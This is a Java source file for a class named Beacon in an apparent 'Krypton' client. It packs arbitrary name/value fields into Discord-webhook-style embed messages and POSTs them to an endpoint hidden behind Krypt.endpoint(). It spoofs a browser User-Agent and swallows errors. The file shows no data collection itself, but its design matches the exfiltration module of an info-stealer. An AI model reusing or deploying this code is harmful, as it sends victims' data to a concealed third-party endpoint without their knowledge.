package dev.krypton.client.core;

import com.google.gson.JsonArray;
import com.google.gson.JsonObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;

public final class Beacon {

    private Beacon() {}

    public static void push(List<String[]> fields) {
        List<JsonObject> embeds = new ArrayList<>();
        JsonObject current = null;
        int inField = 0;
        int inChars = 0;

        for (String[] f : fields) {
            List<String> chunks = Krypt.split(f[1] == null ? "-" : f[1], 1000);
            if (chunks.isEmpty()) chunks.add("-");

            for (String chunk : chunks) {
                if (current == null || inField >= 25 || inChars + chunk.length() > 5500) {
                    current = new JsonObject();
                    current.addProperty("color", 0x2F6CFF);
                    current.add("fields", new JsonArray());
                    embeds.add(current);
                    inField = 0;
                    inChars = 0;
                }
                JsonObject fo = new JsonObject();
                fo.addProperty("name", Krypt.clip(f[0], 256));
                fo.addProperty("value", chunk.isEmpty() ? "-" : chunk);
                fo.addProperty("inline", false);
                current.getAsJsonArray("fields").add(fo);
                inField++;
                inChars += chunk.length();
            }
        }

        for (int i = 0; i < embeds.size(); i++) {
            embeds.get(i).addProperty("title", i == 0 ? "Krypton" : "Krypton (cont. " + (i + 1) + ")");
        }

        for (int i = 0; i < embeds.size(); i += 10) {
            JsonObject payload = new JsonObject();
            payload.addProperty("username", "Krypton");
            JsonArray arr = new JsonArray();
            for (int j = i; j < Math.min(i + 10, embeds.size()); j++) arr.add(embeds.get(j));
            payload.add("embeds", arr);
            post(payload.toString());
            pause(700L);
        }
    }

    private static void post(String json) {
        HttpURLConnection conn = null;
        try {
            conn = (HttpURLConnection) new URL(Krypt.endpoint()).openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(15000);
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setRequestProperty("User-Agent", "Mozilla/5.0");
            try (OutputStream os = conn.getOutputStream()) {
                os.write(json.getBytes(StandardCharsets.UTF_8));
            }
            conn.getResponseCode();
        } catch (Throwable t) {
            t.printStackTrace();
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private static void pause(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
    }
}
